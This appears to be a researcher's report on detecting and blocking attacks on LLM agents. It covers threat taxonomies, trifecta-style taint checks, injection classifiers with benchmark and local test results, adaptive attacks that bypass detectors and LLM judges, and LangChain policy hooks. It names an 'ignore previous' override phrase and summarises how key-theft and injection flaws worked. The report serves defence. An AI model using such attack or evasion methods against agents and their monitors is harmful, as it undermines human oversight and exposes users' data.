# Defensive security for LLM agents: what a small trace/hook toolkit can detect or block

Researched 2026-12-23. Items marked **[Local test]** were run by the researcher on the dev machine (Python 3.14.0, Windows 11, i5-12450H, CPU only). They are small sanity checks, not publishable benchmarks. Links on those items point to the model, data or rules tested, not to a published result.

## 1. Threat taxonomies: current names, IDs, and what is observable from traces

### Takeaway
Three lists matter: **OWASP LLM Top 10 2026** (new, August 2026, reordered from 2025), **OWASP Agentic Top 10 (ASI01-ASI10)** (December 2025, no newer edition found), and **MITRE ATLAS v2026.11**. Label detectors with these IDs, but claim coverage only where the trace contains the evidence: tool names, arguments, results, provenance and token counts.

### Cited Findings

**OWASP Top 10 for LLM Applications 2026**
- The OWASP resource page is dated 3 August 2026. It does not list the entries in HTML; they are in the PDF — [OWASP GenAI](https://genai.owasp.org/home/resources/owasp-genai-llm-top-10-2026/)
- Order and names below are confirmed by two secondary sources, [Cloud Security Alliance](https://cloudsecurityalliance.org/blog/2026/10/21/the-owasp-top-10-for-llm-applications-2026-what-changed-and-why-it-matters) and [Invicti](https://www.invicti.com/blog/web-security/owasp-llm-top-10-2026-whats-new):

| ID | Name | 2025 rank |
|---|---|---|
| LLM01:2026 | Prompt Injection | 1 |
| LLM02:2026 | Sensitive Information Disclosure | 2 |
| LLM03:2026 | Excessive Agency | 6 |
| LLM04:2026 | Supply Chain | 3 |
| LLM05:2026 | Data and Model Poisoning | 4 |
| LLM06:2026 | Unbounded Consumption | 10 |
| LLM07:2026 | Misinformation | 9 |
| LLM08:2026 | Hidden Context Exposure (was System Prompt Leakage) | 7 |
| LLM09:2026 | Vector and Embedding Weaknesses | 8 |
| LLM10:2026 | Improper Output Handling | 5 |

- LLM10 now explicitly covers ANSI/terminal sinks and auto-fetching renderers, which applies directly to a trace viewer. The edition analysed 7,714 incidents (6,639 classifiable), weighted one quarter against three quarters for the community vote — [Invicti](https://www.invicti.com/blog/web-security/owasp-llm-top-10-2026-whats-new)
- OWASP also received an "Agent Control Standard (ACS)" aimed at runtime enforcement. The same announcement expands LLM Top 10 mappings to NIST, ATLAS, CWE and the Agentic Top 10 — [OWASP announcement](https://genai.owasp.org/announcement/owasp-genai-security-project-unveils-2026-top-10-for-llm-applications-new-agent-control-standard-and-sponsors-as-community-tops-30000-members/)

**OWASP Top 10 for Agentic Applications** (published 9 December 2025)
- ASI01 Agent Goal Hijack; ASI02 Tool Misuse; ASI03 Identity & Privilege Abuse; ASI04 Agentic Supply Chain Vulnerabilities; ASI05 Unexpected Code Execution; ASI06 Memory & Context Poisoning; ASI07 Insecure Inter-Agent Communication; ASI08 Cascading Failures; ASI09 Human-Agent Trust Exploitation; ASI10 Rogue Agents — [OWASP blog](https://genai.owasp.org/2025/12/09/owasp-top-10-for-agentic-applications-the-benchmark-for-agentic-security-in-the-age-of-autonomous-ai/)
- Naming varies: some sources use "Tool Misuse **and Exploitation**" (ASI02) and "Unexpected Code Execution **(RCE)**" (ASI05) — [Akto](https://www.akto.io/blog/owasp-top-10-agentic-applications)

**MITRE ATLAS v2026.11** (27 November 2026)
- The release holds 16 tactics, 235 techniques (sub-techniques included) and 44 mitigations — [ATLAS v6 data file](https://github.com/mitre-atlas/atlas-data/tree/main/dist/v6)
- The often-linked `dist/ATLAS.yaml` (5.6.0) says in its own header that it is deprecated. Use `dist/ATLAS-latest.yaml` or `dist/v6/` — [atlas-data](https://raw.githubusercontent.com/mitre-atlas/atlas-data/main/dist/ATLAS.yaml)
- Techniques relevant to agents, exact names, all from the [v6 data file](https://github.com/mitre-atlas/atlas-data/tree/main/dist/v6):
  - Injection: AML.T0051 LLM Prompt Injection (.000 Direct, .001 Indirect, .002 Triggered); AML.T0054 LLM Jailbreak
  - Tools: AML.T0053 AI Agent Tool Invocation; AML.T0086 Exfiltration via AI Agent Tool Invocation; AML.T0101 Data Destruction via AI Agent Tool Invocation; AML.T0098 AI Agent Tool Credential Harvesting; AML.T0099 AI Agent Tool Data Poisoning; AML.T0110 AI Agent Tool Poisoning (.000 Definition and Instructions, .001 Implementation, .002 Runtime Response)
  - Memory/RAG: AML.T0080 AI Agent Context Poisoning (.000 Memory, .001 Thread); AML.T0070 RAG Poisoning
  - Cost: AML.T0034 Cost Harvesting (.002 Agentic Resource Consumption)
  - Output: AML.T0077 LLM Response Rendering; AML.T0136 Exfiltration via AI User Interface
- Mitigations the toolkit could claim, from the same [data file](https://github.com/mitre-atlas/atlas-data/tree/main/dist/v6): AML.M0024 AI Telemetry Logging and Monitoring; AML.M0028 Enforce Access Controls for AI Agent Tools; AML.M0029 Human In-the-Loop for AI Agent Actions; AML.M0030 Restrict AI Agent Tool Invocation on Untrusted Data; AML.M0033 Input and Output Validation for AI Agent Components; AML.M0036 Limit AI Workload Resource Consumption; AML.M0038 AI Agent Scope Drift Detection.

### Inferences
Observability from traces (researcher judgement, not OWASP's):

| Observability | Categories | Evidence in the trace |
|---|---|---|
| **Good (deterministic)** | LLM06 / T0034; LLM03, ASI02 / T0053; LLM02 for secrets with a known format | Token, step and repeat counts; tool name and args against policy; regex matches |
| **Partial** | LLM01, ASI01 / T0051.001; T0086; LLM10 / T0077; ASI05 / T0050; ASI06 / T0080 | Suspicious text or a source-to-sink flow is visible; intent is not. Memory poisoning needs memory writes traced with provenance |
| **Weak** | ASI03, ASI07, ASI08, ASI10; LLM07; LLM08; LLM09 | Needs identity data, cross-agent message auth, or ground truth |
| **Not observable** | LLM04, ASI04, LLM05 | Needs SBOM, artifact or training provenance. One exception: hashing tool definitions between runs reveals a changed tool description (T0110.000) |

- UI wording: "maps to ASI02", not "protects against ASI02".

### Gaps
- The LLM Top 10 2026 PDF was not read directly. Check names against it before printing them in docs.
- AML.T0056 and AML.T0057 (system prompt extraction, LLM data leakage) exist in the deprecated 5.6.0 file but did not appear in the v2026.11 techniques parsed. Their replacements were not traced, so avoid citing them.

## 2. Lethal trifecta / Agents Rule of Two, and taint tracking

### Takeaway
Yes, it can be checked mechanically, **if a human labels each tool**. From a trace you can prove that all three capabilities were used in one session, and in what order. You cannot prove that untrusted content *caused* the external call. A "trifecta exposure" check is therefore an honest, deterministic feature with a clear conservative meaning.

### Cited Findings
- Lethal trifecta: "Access to your private data", "Exposure to untrusted content", and "The ability to externally communicate" in a way that could steal data — [Simon Willison](https://simonwillison.net/2025/Jun/16/the-lethal-trifecta/)
- He calls catching "95% of attacks" "very much a failing grade" in web application security — [Simon Willison](https://simonwillison.net/2025/Jun/16/the-lethal-trifecta/)
- Meta's Agents Rule of Two: until injection can be reliably detected and refused, agents "must satisfy no more than two" within a session of: **[A]** process untrustworthy inputs, **[B]** access sensitive systems or private data, **[C]** change state or communicate externally — [Meta AI](https://ai.meta.com/blog/practical-ai-agent-security/)
- Note that Meta's [C] is broader than Willison's third leg, since it includes state change. If all three are needed, the agent should not run autonomously: it needs supervision such as human approval, or a fresh session. Meta says the rule supplements least privilege and is not a finish line, partly because users may blindly confirm — [Meta AI](https://ai.meta.com/blog/practical-ai-agent-security/)
- **CaMeL**: extracts control and data flow from the trusted query so untrusted data cannot alter program flow, and uses capabilities to block unauthorised data flows at tool-call time. It solves 77% of AgentDojo tasks with provable security, against 84% for an undefended system — [arXiv 2503.18813](https://arxiv.org/abs/2503.18813)
- **FIDES** (Microsoft), all from [arXiv 2505.23643](https://arxiv.org/html/2505.23643):
  - Labels form a lattice: integrity (trusted < untrusted) and confidentiality (public < secret, or reader sets).
  - Tool calls inherit the join of their inputs. LLM outputs conservatively inherit the labels of the **whole conversation history**.
  - Policy P-T: a consequential call proceeds only from trusted context. Policy P-F: an egress call proceeds only if every recipient may read the data.
  - Variables and a quarantined LLM hide untrusted data so the planner is not tainted.
  - On AgentDojo with gpt-4o, successful injections fell from 163 (basic) to 1 with policy checks (0 after excluding two disputed tasks).
  - Limits: text-to-text attacks and implicit flows are not stopped, policy checks reduce utility (up to 24.5% for o3/o4-mini), and evaluation covers one attack type on one benchmark.
- **Invariant Guardrails**: Python-like rules over traces, with `(call: ToolCall) -> (call2: ToolCall)` for flows, for example `get_inbox` followed by `send_email` to an external address — [Invariant README](https://github.com/invariantlabs-ai/invariant). `LocalPolicy.from_string(...).analyze(messages)` runs entirely locally — [README](https://raw.githubusercontent.com/invariantlabs-ai/invariant/HEAD/README.md)
- **Toxic Flow Analysis** builds a graph of possible tool sequences annotated with trust level, sensitivity and exfiltration-sink status. It publishes no accuracy or false-positive data — [Invariant Labs](https://invariantlabs.ai/blog/toxic-flow-analysis). The current tool is Snyk Agent Scan — [snyk/agent-scan](https://github.com/snyk/agent-scan)
- Thoughtworks moved toxic flow analysis to "Trial" in November 2026 — [Technology Radar](https://www.thoughtworks.com/en-gb/radar/techniques/toxic-flow-analysis-for-ai)

### Inferences
Minimal mechanical check:
1. Tool registry with labels: `reads_untrusted`, `reads_private`, `external_sink`, `state_change`. An unlabelled tool gets an "unknown" status, never "safe".
2. Walk spans in order, keeping two sticky session flags, `tainted` and `holds_private`. This is FIDES's conservative history join, reduced to one bit each.
3. At an `external_sink` call with both flags set, record a violation (offline) or require approval (hook). With only `tainted` set and `state_change` true, apply P-T.
4. Optional evidence enrichment: exact or n-gram overlap between private tool output and sink arguments. Report it as "direct data flow observed". Its absence proves nothing, because paraphrase, encoding or implicit flow defeats it.

- Useful severity levels: *capability exposure* (the agent holds tools covering all three; static), *session exposure* (all three used, sink after both sources), *observed flow* (content overlap).
- Expected weakness: sticky taint over-flags. Any assistant that reads email and then sends one will trip it. Mitigate with recipient or domain allowlists (P-F style), and publish the approval rate on benign tasks.
- Labels are the trust root. A tool such as `run_shell` or a generic HTTP client carries all labels at once. A GET request to an attacker-chosen URL is also an external sink.
- Do not call this "taint tracking" without qualification. "Session-level taint flags" is accurate; value-level tracking needs CaMeL/FIDES-style interpretation.

### Gaps
- No published false-positive rate was found for trifecta-style checks on real traces. Measuring this on AgentDojo's benign tasks would be a real contribution.
- Adaptive evidence for design-level systems is thin (see section 4).

## 3. Usable detection tools

### Takeaway
Many named tools are unusable or stale on Python 3.14: LLM Guard (archived, <3.13), Rebuff (archived, <3.13) and NeMo Guardrails (<3.14). Practical picks are (a) a vendored subset of MIT-licensed gitleaks rules in Python `re`, and (b) optionally **one** small ONNX classifier. The newer Apache-2.0 models do much better on tool outputs than the popular ProtectAI model, which has very high false positives there.

### Cited Findings

**Status** (metadata queried 2026-12-23)

| Tool | Licence | Latest / maintenance | Python limit | On 3.14? |
|---|---|---|---|---|
| [LLM Guard](https://github.com/protectai/llm-guard) | MIT | 0.3.16 (May 2025). **Archived**; README says project and its HF models are unmaintained | [>=3.10,<3.13](https://pypi.org/project/llm-guard/) | No. See trap below |
| [Presidio](https://github.com/data-privacy-stack/presidio) (moved from microsoft/) | MIT | 2.2.366 (Oct 2026), active | [>=3.11,<3.15](https://pypi.org/project/presidio-analyzer/) | Yes, resolves with wheels (spaCy 3.8.21) |
| [NeMo Guardrails](https://github.com/NVIDIA-NeMo/Guardrails) | [Apache-2.0](https://raw.githubusercontent.com/NVIDIA-NeMo/Guardrails/HEAD/LICENSE.md) | 0.25.0 (Nov 2026), active | [>=3.11,<3.14](https://pypi.org/project/nemoguardrails/) | **No** |
| [LlamaFirewall](https://github.com/meta-llama/PurpleLlama) | Check repo; GitHub reports no standard SPDX ID | 1.0.3 (May 2025) on [PyPI](https://pypi.org/project/llamafirewall/); parent repo active | None declared | Dependencies resolve; not run |
| [Invariant](https://github.com/invariantlabs-ai/invariant) | Apache-2.0 | 0.3.5 (Jul 2025), last push Jan 2026 | [>=3.10,<4](https://pypi.org/project/invariant-ai/) | Binary-only install fell back to 0.2.0, so likely a source build is needed |
| [Rebuff](https://github.com/protectai/rebuff) | Apache-2.0 | 0.1.1 (Jan 2024). **Archived** | [<3.13](https://pypi.org/project/rebuff/) | No |
| [gitleaks](https://github.com/gitleaks/gitleaks) | MIT | Feature complete, security patches only; author moved to Betterleaks | Go binary | Yes |
| [Betterleaks](https://github.com/betterleaks/betterleaks) | MIT | Active; `pip install betterleaks-cli` | Go binary | Not tested |
| [detect-secrets](https://github.com/Yelp/detect-secrets) | Apache-2.0 | 1.5.0 (May 2024); repo pushed Apr 2026 | None declared | Not tested |
| [TruffleHog](https://github.com/trufflesecurity/trufflehog) | **AGPL-3.0** | Active | Go binary | Avoid vendoring |

- **Install trap [Local test]**: on 3.14, `pip install llm-guard` with wheels only does not fail. It silently resolves to the ancient **0.0.2** — [PyPI](https://pypi.org/project/llm-guard/)

**Llama Prompt Guard 2** (all from the [model card](https://huggingface.co/meta-llama/Llama-Prompt-Guard-2-86M) unless noted)
- 86M and 22M backbone sizes; 512-token window, so longer text must be split; Llama 4 Community License, with a "Built with Llama" notice required on distribution.
- Latency is reported only on an A100 GPU: 92.4 ms (86M) and 19.3 ms (22M) at 512 tokens. **No CPU figure is given.**
- Self-reported English recall at 1% FPR: 97.5% (86M), 88.7% (22M). AgentDojo attack prevention at 3% utility loss: 81.2% and 78.4%, versus 22.2% for ProtectAI.
- The official repo is manually gated ([API metadata](https://huggingface.co/api/models/meta-llama/Llama-Prompt-Guard-2-86M)). A third-party ungated ONNX copy exists — [gravitee-io](https://huggingface.co/gravitee-io/Llama-Prompt-Guard-2-22M-onnx)

**LlamaFirewall** on AgentDojo (vendor paper, [arXiv 2505.03574](https://arxiv.org/html/2505.03574))

| Configuration | Attack success | Utility |
|---|---|---|
| None | 17.6% | 47.7% |
| Prompt Guard 2 86M | 7.5% | 47.0% |
| AlignmentCheck (Llama 4 Maverick) | 2.9% | 43.1% |
| Both | 1.75% | 42.7% |

- AlignmentCheck audits the agent's reasoning trace with an LLM. It is experimental, adds significant latency, and can itself be injected. The evaluation mostly covers "important instructions" attacks — [arXiv 2505.03574](https://arxiv.org/html/2505.03574)

**Independent comparison on agent tool outputs** (October 2026, single-author preprint, static attacks only, code released) — [arXiv 2610.03448](https://arxiv.org/pdf/2610.03448)

| Detector | Params | FPR on benign AgentDojo outputs | Tasks blocked | TPR @1% FPR AgentDojo | TPR @1% FPR second agent benchmark (retail/airline) | TPR @1% FPR BIPIA |
|---|---|---|---|---|---|---|
| ProtectAI v2 | 184M | 30.1% | 69.1% | 0.5% | 10.1% | 0.7% |
| PIGuard | 184M | 29.5% | 59.8% | 2.1% | 52.7% | 95.1% |
| Prompt Guard 2 22M | 71M | 0.0% | 0.0% | 60.9% | 60.8% | 31.7% |
| Prompt Guard 2 86M | 279M | 0.6% | 2.1% | 69.4% | 57.9% | 10.4% |
| Wolf Defender | 308M | 0.9% | 3.1% | 73.8% | 90.8% | 3.5% |
| Horizon-Labs base | 308M | 0.0% | 0.0% | 82.2% | 100.0% | 37.7% |

- "Params" counts embeddings, which is why Prompt Guard "86M" appears as 279M.
- Rankings barely transfer: Kendall tau between BIPIA and AgentDojo is 0.01. False-positive rates do transfer between the two agent benchmarks (0.67) but are not predicted by FPR on ordinary prose — [same paper](https://arxiv.org/pdf/2610.03448)

**Newer small open models**
- [Horizon-Labs/prompt-injection-guard-small](https://huggingface.co/Horizon-Labs/prompt-injection-guard-small): Apache-2.0, ungated, 141M params, 268 MB quantised ONNX, 8k context, published Sept 2026. The card is unusually candid: it includes an overlap audit, reports that v2.3 flagged about 49% of held-out terse status lines (v2.7: 1.9%), and discloses a tokenizer bug that hid text inside ANSI OSC sequences (fixed in v2.7.1). Pin the revision.
- [wolf-defender-prompt-injection-edge](https://huggingface.co/patronus-studio/wolf-defender-prompt-injection-edge): Apache-2.0, 80M params, 58-64 MB quantised ONNX, English and German; the card warns that adaptive attacks may evade it. Its training list **includes NotInject and deepset/prompt-injections**, so scores on those sets are contaminated.
- On Horizon's own claim set, Prompt Guard 2 86M caught only 14.8% of injected documents, against 69.4% on AgentDojo above. The vendor notes this reflects scope: Prompt Guard targets explicit jailbreak phrasing, at default threshold — [Horizon card](https://huggingface.co/Horizon-Labs/prompt-injection-guard-small)

**[Local test] CPU latency**, onnxruntime 1.32, 4 threads, random tokens, p50 in ms

| Model (ONNX file) | 64 tok | 128 | 256 | 512 |
|---|---|---|---|---|
| [ProtectAI v2](https://huggingface.co/protectai/deberta-v3-base-prompt-injection-v2) fp32, 739 MB | 66 | 126 | 286 | 787 |
| [Horizon small](https://huggingface.co/Horizon-Labs/prompt-injection-guard-small) quantised, 268 MB | 32 | 60 | 120 | 276 |
| [Wolf Edge](https://huggingface.co/patronus-studio/wolf-defender-prompt-injection-edge) x86 weight-only, 64 MB | 77 | 95 | 134 | 263 |

- Default threading was far slower and erratic (Horizon small took about 2.1 s at 512 tokens in one run). Set `intra_op_num_threads` explicitly.
- `tokenizers` 1.0.0 (Dec 2026) dropped `enable_truncation`; the test needed `tokenizers<1`.

**[Local test] flag rate at threshold 0.5**

| Set | ProtectAI v2 | Horizon small | Wolf Edge | One naive "ignore previous..." regex |
|---|---|---|---|---|
| [InjecAgent](https://github.com/uiuc-kang-lab/InjecAgent) base, direct harm, n=150 (TPR) | 78% | 57% | 53% | **0%** |
| InjecAgent base, data stealing, n=150 (TPR) | 53% | 90% | 97% | **0%** |
| InjecAgent *enhanced*, direct harm, n=150 (TPR) | 100% | 100% | 100% | **100%** |
| InjecAgent templates, benign filler, n=51 from 17 templates (FPR) | **53%** | 0% | 0% | 0% |
| [NotInject](https://huggingface.co/datasets/leolee99/NotInject), n=339 (FPR) | **43%** | 3.5% | 4.7% (contaminated) | 0% |
| [deepset test](https://huggingface.co/datasets/deepset/prompt-injections), 60 injected (TPR) | 37% | 58% | 47% (contaminated) | 5% |

- The enhanced split shares one fixed prefix, so a single regex scores 100% on it. This shows how easily a detector number can mislead.

**Secrets regexes**
- gitleaks' config has 222 rules, 130 with an entropy threshold — [gitleaks.toml](https://github.com/gitleaks/gitleaks/blob/master/config/gitleaks.toml)
- **[Local test]** 199 of 222 compile directly in Python 3.14 `re`. The rest fail mainly because Go allows a mid-pattern `(?i)`; rewriting it as a scoped `(?i:...)` group made 221 compile (the last is path-only). Rule match-equivalence with Go was not verified.
- **[Local test]** Over a 10 KB string: 175 ms for all rules, **7 ms** when each rule is gated by its gitleaks `keywords` list — [gitleaks.toml](https://github.com/gitleaks/gitleaks/blob/master/config/gitleaks.toml)

**PII**
- Presidio's CREDIT_CARD and IBAN_CODE use pattern plus checksum; EMAIL_ADDRESS uses pattern, context and RFC-822 validation; PERSON, LOCATION and NRP use custom logic and context — [Presidio docs](https://presidio.dataprivacystack.org/supported_entities/)
- LangChain's `PIIMiddleware` already ships `email`, `credit_card`, `ip`, `mac_address` and `url`, plus custom regex or function detectors — [LangChain docs](https://docs.langchain.com/oss/python/langchain/middleware/built-in)

### Inferences
- **Recommended**: secrets regexes (gating, entropy, allowlist) plus email and checksum-validated card numbers. Keep Presidio as an optional extra; name detection in tool JSON is likely noisy and adds spaCy and a language model.
- **Optional extra**: one ONNX classifier behind a `Detector` interface, run asynchronously on tool results, as an advisory score. Horizon small is the default candidate: best measured false-alarm profile among those run locally, permissive, ungated. It is three months old and mostly vendor-evaluated.
- Do not adopt LLM Guard, Rebuff or ProtectAI v2 for tool outputs, despite their prominence in older guides.
- Rather than depend on Invariant (stale), copy the idea: a few rules as plain Python functions over ordered tool calls.

### Gaps
- No independent CPU latency for Prompt Guard 2 was found, and it was not tested because it is gated.
- The independent paper tested Horizon *base*, not *small*. No precision figures for gitleaks rules on agent traces were found; measure your own.
- Actual LlamaFirewall, Invariant and Presidio runtime on 3.14 was not exercised, only dependency resolution.

## 4. Robustness: adaptive attacks and why design-level controls beat classifiers

### Takeaway
Every detector tested by strong adaptive attackers was bypassed, mostly above 90%. Treat classifiers as signals for unsophisticated attacks. Put blocking authority in deterministic checks on actions, whose guarantee does not depend on recognising malicious text.

### Cited Findings
- "The Attacker Moves Second" (Nasr, Carlini, Tramèr and others, Oct 2025) bypassed 12 recent defenses, most with attack success above 90%, although the majority originally reported near-zero — [arXiv 2510.09023](https://arxiv.org/abs/2510.09023)
- For filters specifically: Protect AI, PromptGuard and Model Armor exceeded 90% attack success; PIGuard reached 71%. Human red-teamers succeeded in all evaluated cases. The authors call detectors "a useful–but limited–component of a broader defense strategy" — [arXiv 2510.09023 HTML](https://arxiv.org/html/2510.09023)
- Standard cross-validation overstates malicious-prompt classifier AUC by 8.0-16.5 points compared with leave-one-dataset-out testing — [arXiv 2602.14161](https://arxiv.org/abs/2602.14161)
- AgentDojo's own defense table with GPT-4o — [arXiv 2406.13352](https://arxiv.org/html/2406.13352):

| Defense | Benign utility | Targeted attack success |
|---|---|---|
| None | 69.0% | 57.69% |
| Injection detector | 41.49% | 7.95% |
| Tool filter (design-level) | 73.13% | 6.84% |

- The tool filter matched the detector's protection without the utility loss. It fails when tools cannot be planned in advance, or when the task's own tools suffice for the attack (17% of cases) — [arXiv 2406.13352](https://arxiv.org/html/2406.13352)
- Counter-evidence and caution: a June 2026 paper notes that CaMeL, FIDES, Progent and similar were validated only on static benchmarks. Its small test on Progent cut attack success from 25.8% to 4.2%, and an adaptive attack did not raise it (2.6%). The authors say this is "consistent with, but do not establish" the claim that deterministic enforcement is harder to beat: weak model, one black-box attack template — [arXiv 2606.26479](https://arxiv.org/abs/2606.26479)

### Inferences
- The base-rate problem supports advisory-only use. Illustration: at 1% FPR, 70% TPR and 1 injected output in 1,000, about 6.5% of alerts are real (0.0007 / (0.0007 + 0.00999)).
- Deterministic checks can also be bypassed, through wrong labels, missing hooks, allowlisted-but-dangerous tools or approval fatigue. Their failure modes are enumerable and testable, which is the honest advantage.

**Suggested honest claims**

| Feature | Can say | Must not say |
|---|---|---|
| Allowlist / arg validation / budgets | "Blocks any call violating the policy, for tools routed through the hook" | "Prevents prompt injection" |
| Trifecta check | "Flags sessions where labelled tools complete all three legs" | "Detects exfiltration" |
| Injection classifier | "Caught X% of static benchmark attacks at Y% FPR on Z; adaptive attackers will do better" | "Stops 9x% of attacks" |
| Secret scan | "Finds secrets matching N known formats" | "No secrets in traces" |

### Gaps
- No adaptive evaluation of the 2026 agent-oriented detectors (Horizon, Wolf Defender) by an independent party was found.

## 5. Benchmarks and datasets for measuring a detector

### Takeaway
For a small project use **InjecAgent** (JSON files, no LLM needed) for detection and **AgentDojo ground-truth replay** for benign tool outputs and policy false positives. Add **NotInject** for over-defense. Treat deepset and BIPIA as secondary.

### Cited Findings

| Dataset | Size | Licence | Notes |
|---|---|---|---|
| [AgentDojo](https://github.com/ethz-spylab/agentdojo) | [97 user tasks, 629 security cases, 4 suites](https://arxiv.org/html/2406.13352); 70 or 74 tools (paper is inconsistent) | MIT | [PyPI 0.1.35](https://pypi.org/project/agentdojo/), Python >=3.10; dependencies resolve on 3.14 **[Local test]**, but pull in many LLM SDKs |
| [InjecAgent](https://github.com/uiuc-kang-lab/InjecAgent) | [1,054 cases, 17 user tools, 62 attacker tools](https://arxiv.org/abs/2403.02691): 510 direct harm + 544 data stealing (counted in the files) | MIT | Base and "enhanced" settings; only 17 distinct user cases, so benign diversity is low |
| [deepset/prompt-injections](https://huggingface.co/datasets/deepset/prompt-injections) | 662 rows (546 train, 116 test) | Conflict: card tag says Apache-2.0, embedded metadata says CC-BY-4.0 | Direct prompts, not tool outputs; used in training several detectors |
| [BIPIA](https://github.com/microsoft/BIPIA) | [~1,200 benign / 2,435 injected in one test-half setup](https://arxiv.org/pdf/2610.03448) (derived, not the full size) | Code [MIT](https://raw.githubusercontent.com/microsoft/BIPIA/HEAD/LICENSE); WebQA and Summarization contexts must be built from source for licence reasons | Repo **archived**; tested on Ubuntu 20.04; PIGuard trained on it |
| [NotInject](https://huggingface.co/datasets/leolee99/NotInject) | 339 benign prompts with trigger words | MIT | Measures over-defense only |
| [LLMail-Inject](https://huggingface.co/datasets/microsoft/llmail-inject-challenge) | Not counted | MIT | Attacks from a public adaptive email challenge; used in training Horizon and Wolf models |

- Method worth copying (no LLM required): replay AgentDojo's ground-truth tool calls in the clean environment to get 339 outputs that are benign by construction, then replay with injections and label an output as injected if it **differs** from the clean one. Substring matching fails because YAML re-wraps text. Code is public — [arXiv 2610.03448](https://arxiv.org/pdf/2610.03448)
- That paper's rules: measure FPR on the agent's own tool outputs and translate it into blocked tasks; report detection at fixed low FPR; audit training overlap — [arXiv 2610.03448](https://arxiv.org/pdf/2610.03448)

### Inferences
Small evaluation plan:
1. *Policies*: replay the 97 AgentDojo ground-truth tasks through the hook and report how many benign tasks are blocked or need approval. Replay injection-task tool calls and report how many are stopped. This is deterministic, free and CI-friendly.
2. *Classifier*: TPR on InjecAgent base and enhanced **separately**; FPR on AgentDojo clean outputs and NotInject; confidence intervals; a trivial regex baseline; p50/p95 latency.
3. *Secrets*: synthetic positives per rule plus benign trace strings (UUIDs, hashes, base64) for false positives.
- Do not tune thresholds on the reported set.

### Gaps
- BIPIA's full sample counts were not verified from a primary source.
- The deepset licence conflict is unresolved; do not redistribute the data.

## 6. Enforcing policy in LangChain / LangGraph

### Takeaway
LangChain 1.x middleware covers nearly everything needed. `wrap_tool_call` is the enforcement point: return a `ToolMessage` without calling `handler` to block. Limits, HITL and PII redaction already exist, so build the policy decision and the audit record, not new plumbing.

### Cited Findings
- Versions on 2026-12-23: [langchain 1.7.1](https://pypi.org/project/langchain/) and [langgraph 1.3.6](https://pypi.org/project/langgraph/), both MIT and Python >=3.11.
- `wrap_tool_call(request, handler) -> ToolMessage | Command`. The handler may be called zero times (short-circuit), once, or several times (retry). The first middleware in the list wraps all others — [LangChain custom middleware](https://docs.langchain.com/oss/python/langchain/middleware/custom)
- `ToolCallRequest` fields: `tool_call` (name, args, id), `tool` (`None` if unregistered), `state`, `runtime`. Modify via `request.override(...)`; direct assignment is deprecated. An async wrapper type exists as well — [LangGraph source](https://raw.githubusercontent.com/langchain-ai/langgraph/main/libs/prebuilt/langgraph/prebuilt/tool_node.py)
- Built-ins — [LangChain built-in middleware](https://docs.langchain.com/oss/python/langchain/middleware/built-in):
  - `ToolCallLimitMiddleware(tool_name=None, thread_limit, run_limit, exit_behavior="continue"|"error"|"end")`; thread limits need a checkpointer.
  - `ModelCallLimitMiddleware(thread_limit, run_limit, exit_behavior="end"|"error")`.
  - `PIIMiddleware(type, strategy="block"|"redact"|"mask"|"hash", apply_to_input=True, apply_to_output=False, apply_to_tool_results=False)`. Tool-result scanning is **off by default**, and tool-call arguments and reasoning are not checked.
  - `AutoModeMiddleware` (beta): a decision model blocks calls with risk probability >= 0.5; unlisted tools run unclassified.
  - `ToolSearchMiddleware`: deferring a tool "does not restrict access"; use a tool-call hook for permissions.
  - Code-interpreter calls bypass per-tool approval. Shell redaction rules "do not prevent exfiltration of secrets" under host execution.
- HITL — [LangChain HITL docs](https://docs.langchain.com/oss/python/langchain/human-in-the-loop):
  - `HumanInTheLoopMiddleware(interrupt_on={tool: True|False|InterruptOnConfig})`; decisions are approve, edit, reject, respond. A checkpointer and `thread_id` are required.
  - Conditional `when` predicate (langchain>=1.3.3) receives the `ToolCallRequest`. It **runs again on resume and must return the same result**; if it returns False on resume, the tool runs and the reviewer's answer is ignored.
  - Use `reject`, not `respond`, to deny: `respond` is recorded as a successful tool result.
  - Resume with `Command(resume={"decisions": [...]})`, in order. Place HITL before retry middleware.

### Inferences
Sketch, assembled from the documented signatures and **not executed**:

```python
class PolicyMiddleware(AgentMiddleware):
    def wrap_tool_call(self, request, handler):
        d = self.policy.check(request.tool_call["name"], request.tool_call["args"], request.state)
        self.audit(d)                       # rule id, decision, reason: always, even on allow
        if d.action == "block":
            return ToolMessage(content=f"Blocked by policy {d.rule_id}",
                               tool_call_id=request.tool_call["id"], status="error")
        return handler(request)
```

- Implement `awrap_tool_call` too, or async agents may skip or fail the check.
- Policy order: deny unknown tools; validate args (Pydantic, plus domain, path and recipient allowlists on *parsed* URLs and resolved paths, never substring); trifecta state; repeat-call limit on `(tool, canonical args hash)`; token/cost budget.
- Trifecta state must be read consistently on HITL resume. Persist the decision in graph state or compute it purely from message history, because of the `when` re-evaluation rule above.
- Parallel tool calls in one turn can race the taint flag: a read and a send may be issued together. Evaluate the whole batch in `after_model`, or treat sibling calls as concurrent sources.
- Fail closed for enforcement errors and fail open for telemetry errors. Offer a `monitor` mode versus `enforce` mode and show which was active in the UI.
- The hook covers only tools run through the agent's tool node. Direct SDK calls, provider-hosted server-side tools and code inside a tool bypass it. State this in the README.
- Do not echo policy internals or raw matched secrets in the block message: the model, and possibly an attacker, reads it.

### Gaps
- `awrap_tool_call` naming was not confirmed on the fetched docs page (the source confirms an async wrapper type). Check before coding.
- The trifecta/HITL combination was not tested end to end.

## 7. Security of the observability tool itself

### Takeaway
The trace store concentrates secrets and attacker-controlled text, then shows both to a privileged viewer and to an LLM judge. Redact before persistence, render everything as inert text, treat judge verdicts as untrusted, and never let a stored key be sent to an editable URL. Comparable products had each kind of web flaw in 2026.

### Cited Findings
- **Sensitive content**: OpenTelemetry's GenAI blog says prompt content and tool arguments "can contain sensitive data" and are not captured by default; only metadata is recorded unless content capture is enabled — [OpenTelemetry](https://opentelemetry.io/blog/2026/genai-observability/)
- **Stored XSS in peers**: MLflow through 3.10.1 had stored XSS from unsafe parsing of YAML model artifacts in the web UI (CVE-2026-33865), and an authorization bypass on an AJAX artifact-download endpoint (CVE-2026-33866) — [CERT Polska](https://cert.pl/en/posts/2026/04/CVE-2026-33865/)
- Langflow had stored XSS through Markdown rendering with `rehypeRaw` — [IBM bulletin](https://www.ibm.com/support/pages/security-bulletin-stored-cross-site-scripting-xss-langflow-markdown-rendering-rehyperaw)
- **API key theft**: Langfuse CVE-2026-41487. A low-privilege member could change an LLM connection's base URL and leave the secret blank; the server then sent the stored provider key to the attacker's host during the connection test. Self-hosted 3.68.0 to before 3.167.0 was affected — [GHSA-2524-j966-gfgh](https://github.com/langfuse/langfuse/security/advisories/GHSA-2524-j966-gfgh)
